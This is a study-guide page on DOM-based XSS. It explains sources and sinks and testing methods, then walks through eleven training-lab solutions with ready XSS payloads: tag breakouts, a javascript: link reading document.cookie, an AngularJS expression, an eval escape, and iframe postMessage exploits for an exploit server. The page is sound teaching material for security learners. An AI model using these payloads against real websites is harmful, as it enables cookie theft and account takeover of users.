[Home](../README.md) / [All topics](README.md) / Browser attacks

# DOM-based XSS

> **In plain words:** The page's own JavaScript handles input unsafely.

This time the server is innocent. The page's own JavaScript picks up something from the URL and drops it in a dangerous place. We just have to follow the trail from start to finish.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [How to test](#how-to-test) · [Labs: common sinks](#labs-common-sinks) · [Labs: third-party libraries](#labs-third-party-libraries) · [Labs: reflected and stored DOM XSS](#labs-reflected-and-stored-dom-xss) · [Labs: web messages](#labs-web-messages) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (11)</b></summary>

1. [document.write with location.search](#lab-documentwrite-with-locationsearch)
2. [document.write inside a select element](#lab-documentwrite-inside-a-select-element)
3. [innerHTML with location.search](#lab-innerhtml-with-locationsearch)
4. [jQuery link address](#lab-jquery-link-address)
5. [jQuery hashchange event](#lab-jquery-hashchange-event)
6. [AngularJS expression](#lab-angularjs-expression)
7. [Reflected DOM XSS](#lab-reflected-dom-xss)
8. [Stored DOM XSS](#lab-stored-dom-xss)
9. [Message placed into the page](#lab-message-placed-into-the-page)
10. [Message used as a URL](#lab-message-used-as-a-url)
11. [Message read with JSON.parse](#lab-message-read-with-jsonparse)

</details>

## So, what is it?

The DOM is the browser's live model of a page, which JavaScript can read and change.

- A **source** is where the script reads input, such as `location.search`.
- A **sink** is a function that can run or display that input, such as `document.write`.

DOM XSS happens when input travels from a source to a sink without being made safe.

## Impact: why should you care?

Quiet attacks are the hard ones to notice:

- The same as for other XSS: stolen data, actions as the victim and account takeover.
- The payload may never reach the server, for example after `#` in a URL, so logs and firewalls can miss it.

## How to test

You need a browser with developer tools. Burp Suite can do much of the scanning.

### HTML sinks

1. Put a random word in the source, for example in the URL.
2. Search for it with developer tools. **View source** does not show changes made by JavaScript.
3. Look at where it appears, such as inside a quoted attribute.
4. Try to break out of that place.

Browsers may URL-encode `location.search` and `location.hash`. If the value stays encoded, the attack is unlikely to work.

### JavaScript sinks

1. Find where the code reads the source.
2. Add a breakpoint in the debugger and follow the value.
3. When it reaches a sink, check its content and adjust your input.

### DOM Invader

This extension comes with Burp's built-in browser. It helps find DOM XSS, including through web messages and prototype pollution.

## Labs: common sinks

Open your browser's developer tools. They're your torch in here.

### Lab: document.write with location.search

**Your goal:** Show an alert.

**The method:** Your search word is written inside an image tag. Close the tag and add your own.

**Let's do it, step by step**

1. Search for a random word and inspect the page. It is inside an `img src` attribute.
2. Search for:

```html
"><svg onload=alert(1)>
```

### Lab: document.write inside a select element

**Your goal:** Show an alert from the stock checker.

**The method:** The page reads `storeId` from the URL and writes it into a drop-down list. Close the list first.

**Let's do it, step by step**

1. Open a product and add `&storeId=abcd` to the URL. The word appears in the list.
2. Change it to:

```text
product?productId=1&storeId=abcd</select><img src=1 onerror=alert(1)>
```

### Lab: innerHTML with location.search

**Your goal:** Show an alert.

**The method:** `innerHTML` does not run `script` tags or `svg onload`, but a broken image still works.

**Let's do it, step by step**

1. Search for:

```html
<img src=1 onerror=alert(1)>
```

2. The image can't load, so its error event runs.

## Labs: third-party libraries

### Lab: jQuery link address

**Your goal:** Make the **Back** link show the page's cookie.

**The method:** The page takes the link address from the URL:

```javascript
$('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
```

**Let's do it, step by step**

1. Open the feedback page and find `returnPath` in the URL.
2. Change it to `returnPath=javascript:alert(document.cookie)`.
3. Click **Back**.

### Lab: jQuery hashchange event

**Your goal:** Call `print()` in the victim's browser.

**The method:** The page looks for a blog post named after `#`. Old jQuery versions create HTML from that text.

```javascript
$(window).on('hashchange', function(){
  var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
  if (post) post.get(0).scrollIntoView();
});
```

**Let's do it, step by step**

1. In the console, run `window.location.hash.slice(1)` to see the value it reads.
2. Put this on the exploit server. It changes the hash without any help from the victim:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

3. Deliver it.

### Lab: AngularJS expression

**Your goal:** Show an alert although angle brackets are encoded.

**The method:** When a page uses `ng-app`, AngularJS runs code inside `{{ }}`.

**Let's do it, step by step**

1. Search the page source for `ng-app`. Other hints are `ng-controller`, `ng-model`, `ng-repeat`, `ng-bind` and `ng-if`.
2. Search for:

```text
{{$on.constructor('alert(1)')()}}
```

## Labs: reflected and stored DOM XSS

### Lab: Reflected DOM XSS

**Your goal:** Show an alert.

**The method:** The server returns your word in JSON, and the page passes it to `eval()`. Quotes are escaped, but backslashes are not.

**Let's do it, step by step**

1. Search for a word and find it in the JSON response.
2. Open `searchResults.js` and find `eval()`.
3. Search for:

```text
\"-alert(1)}//
```

4. The response becomes:

```json
{"searchTerm":"\\"-alert(1)}//", "results":[]}
```

Your backslash cancels the site's one, so the quote closes the string. `}` ends the object and `//` hides the rest.

### Lab: Stored DOM XSS

**Your goal:** Show an alert from a comment.

**The method:** The site encodes angle brackets with `replace()`, which changes only the first match. Give it a spare pair to use up.

**Let's do it, step by step**

1. Post this comment:

```html
<><img src=1 onerror=alert(1)>
```

2. Return to the blog post.

## Labs: web messages

Pages can talk to each other with `postMessage`. Trouble starts when a page believes a message from anybody.

### Lab: Message placed into the page

**Your goal:** Call `print()`.

**The method:** The page inserts the message as HTML and never checks who sent it.

**Let's do it, step by step**

1. Find `addEventListener('message'` in the home page's source.
2. Put this on the exploit server and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')"></iframe>
```

### Lab: Message used as a URL

**Your goal:** Call `print()`.

**The method:** The page opens the address in the message if `http:` appears **anywhere** in it. We hide it in a comment at the end.

```javascript
window.addEventListener('message', function(e) {
  var url = e.data;
  if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
  }
}, false);
```

**Let's do it, step by step**

1. Put this on the exploit server and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
```

### Lab: Message read with JSON.parse

**Your goal:** Call `print()`.

**The method:** The page reads JSON. For the type `load-channel` it uses your address in an iframe:

```javascript
case "load-channel":
  ACMEplayer.element.src = d.url;
  break;
```

**Let's do it, step by step**

1. Put this on the exploit server and deliver it:

```html
<iframe src=https://YOUR-LAB-ID.web-security-academy.net/ onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

## Mitigation: how do we fix it?

The cure is the same family of habits:

Use the same steps as for [XSS](19-cross-site-scripting.md). For web messages, also check the sender's origin.

---

### Before you go

From source to sink, you followed the whole trail. Now let's meet the bouncer who should have stopped you.

Previous: [Cross-site scripting (XSS)](19-cross-site-scripting.md) | Next: [Content Security Policy (CSP)](21-content-security-policy.md)
